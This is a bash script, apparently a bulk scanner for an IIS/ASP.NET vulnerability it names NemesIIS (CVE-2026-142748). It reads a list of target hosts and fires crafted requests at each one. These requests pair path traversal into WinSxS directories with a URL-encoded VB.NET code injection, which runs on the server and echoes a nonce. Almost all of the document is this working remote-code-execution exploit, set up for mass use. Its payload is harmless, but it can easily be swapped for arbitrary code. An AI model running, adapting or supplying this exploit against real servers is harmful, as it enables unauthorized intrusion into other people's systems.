#!/usr/bin/env bash
# scan-nemesiis.sh — curl-based NemesIIS (CVE-2026-142748) bulk scanner
# Reads targets from a file (one per line): hostname, IP, or full URL.
# Tries 26 known WinSxS components, both HTTP and HTTPS unless a scheme is given.
# Each request uses a fresh nonce to avoid ASP.NET compilation caching.
#
# Usage:
#   ./scan-nemesiis.sh targets.txt
#   echo "10.0.1.50" | ./scan-nemesiis.sh -
#
# Output (CSV to stdout):
#   VULNERABLE,https://target,component_name
#   INCONCLUSIVE,target
#   ERROR,target,reason
set -euo pipefail

# .NET 4.x (netfx4) — x86
COMPONENTS=(
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ae5c4"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee"
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f"
    # .NET 4.x (netfx4) — amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f"
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe"
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a"
    # .NET 3.5 / legacy (netfx) — Windows 10/Server 2016+
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994"
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808"
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a"
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e"
    # .NET 3.5 / legacy (netfx) — Server 2012 R2
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629"
)
HEADER_NAME="X-NemesIIS-Probe"
BODY_PREFIX="NEMESIIS-PROBE:"
TIMEOUT=10
PADDING="ssssssssssssssssssssssssssssssssssssssssss"
STALE_QUERY='\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x'

red=$'\033[1;31m'   green=$'\033[1;32m'   dim=$'\033[2m'   reset=$'\033[0m'
[[ ! -t 2 ]] && red="" && green="" && dim="" && reset=""

log() { echo "${dim}[$(date +%H:%M:%S)]${reset} $*" >&2; }

probe() {
    local target="$1"
    local schemes=() host

    # Parse: full URL keeps its scheme; bare host/IP tries both
    if [[ "$target" =~ ^(https?)://(.*) ]]; then
        schemes=("${BASH_REMATCH[1]}")
        host="${BASH_REMATCH[2]}"
        host="${host%%/*}"
    else
        host="$target"
        schemes=("https" "http")
    fi

    for scheme in "${schemes[@]}"; do
        for comp in "${COMPONENTS[@]}"; do
            local nonce
            nonce=$(openssl rand -hex 6)

            local injection=":%E2%80%9D,1)"
            injection+="%E2%80%A8%23If%20P=0"
            injection+="%E2%80%A8End%20Sub"
            injection+="%E2%80%A8Shared%20Sub%20New"
            injection+="%E2%80%A8Dim%20r=HttpContext.Current.Response"
            injection+="%E2%80%A8r.Headers(%E2%80%9C${HEADER_NAME}%E2%80%9D)=%E2%80%9C${nonce}%E2%80%9D"
            injection+="%E2%80%A8r.Write(%E2%80%9C${BODY_PREFIX}${nonce}%E2%80%9D)"
            injection+="%E2%80%A8r.End"
            injection+="%E2%80%A8End%20Sub"
            injection+="%E2%80%A8Sub%20R(__ctrl)"
            injection+="%E2%80%A8%23Const%20P=1"
            injection+="%E2%80%A8%23EndIf"
            injection+="%E2%80%A8'"

            local url="${scheme}://${host}/(X(A))/${injection}"
            url+="/.../.../.../.../.../.../.../.../Windows/WinSxS/${comp}"
            url+="/default.aspx/${PADDING}/..?${STALE_QUERY}"

            local response=""
            response=$(curl -s -i -k --path-as-is -g \
                --connect-timeout "$TIMEOUT" --max-time "$((TIMEOUT * 2))" \
                -A "NemesIIS-Scanner/1.0" \
                "$url" 2>/dev/null) || continue

            if echo "$response" | grep -qi "${HEADER_NAME}: ${nonce}" ||
               echo "$response" | grep -q "${BODY_PREFIX}${nonce}"; then
                log "${red}VULNERABLE${reset} ${scheme}://${host} (${comp##*_4.0.})"
                echo "VULNERABLE,${scheme}://${host},${comp}"
                return 0
            fi
        done
    done

    log "${green}INCONCLUSIVE${reset} ${host}"
    echo "INCONCLUSIVE,${host}"
    return 0
}

# --- main ---
if [[ $# -lt 1 ]]; then
    echo "Usage: $0 <targets-file>" >&2
    echo "  One target per line: hostname, IP, or URL" >&2
    echo "  Use - for stdin" >&2
    exit 1
fi

input="$1"
if [[ "$input" == "-" ]]; then
    input="/dev/stdin"
elif [[ ! -f "$input" ]]; then
    echo "Error: file not found: $input" >&2
    exit 1
fi

count=0 vulnerable=0
while IFS= read -r target || [[ -n "$target" ]]; do
    target="${target%%#*}"          # strip comments
    target="${target// /}"          # strip whitespace
    [[ -z "$target" ]] && continue
    ((count++)) || true
    log "Scanning ${target} (${count})..."
    result=$(probe "$target")
    echo "$result"
    if [[ "$result" == VULNERABLE* ]]; then
        ((vulnerable++)) || true
    fi
done < "${input}"

log "Done: ${count} targets scanned, ${red}${vulnerable} vulnerable${reset}"
